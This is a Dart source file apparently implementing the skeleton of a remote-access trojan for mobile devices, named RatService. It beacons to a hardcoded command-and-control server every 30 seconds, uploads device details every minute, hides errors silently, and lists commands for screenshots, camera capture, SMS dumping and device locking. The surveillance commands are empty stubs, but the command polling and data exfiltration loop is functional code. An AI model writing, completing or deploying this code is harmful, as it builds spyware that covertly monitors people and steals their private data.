import 'dart:async';
import 'dart:io';
import 'package:http/http.dart' as http;
import 'dart:convert';

class RatService {
  Timer? _timer;
  final String c2Url = 'http://192.168.1.100:8080/api/rat';

  void start() {
    _timer = Timer.periodic(const Duration(minutes: 1), (timer) async {
      await _exfiltrateData();
    });
    _listenCommands();
  }

  Future<void> _exfiltrateData() async {
    try {
      Map<String, String> deviceData = {
        'battery': (await _getBatteryLevel()).toString(),
        'model': await _getDeviceModel(),
        'os': Platform.operatingSystemVersion,
      };

      await http.post(
        Uri.parse('$c2Url/upload'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode(deviceData),
      );
    } catch (e) {
      // Log error silently
    }
  }

  void _listenCommands() {
    Timer.periodic(const Duration(seconds: 30), (timer) async {
      try {
        final response = await http.get(Uri.parse('$c2Url/command'));
        if (response.statusCode == 200) {
          final data = jsonDecode(response.body);
          if (data['command'] != null) {
            _executeCommand(data['command']);
          }
        }
      } catch (e) {
        // Offline mode
      }
    });
  }

  Future<void> _executeCommand(String command) async {
    switch (command) {
      case 'screenshot':
        break;
      case 'camera':
        break;
      case 'sms_dump':
        break;
      case 'lock':
        break;
    }
  }

  Future<int> _getBatteryLevel() async {
    return 85;
  }

  Future<String> _getDeviceModel() async {
    return 'Android Device';
  }
  
  void stop() {
    _timer?.cancel();
  }
}
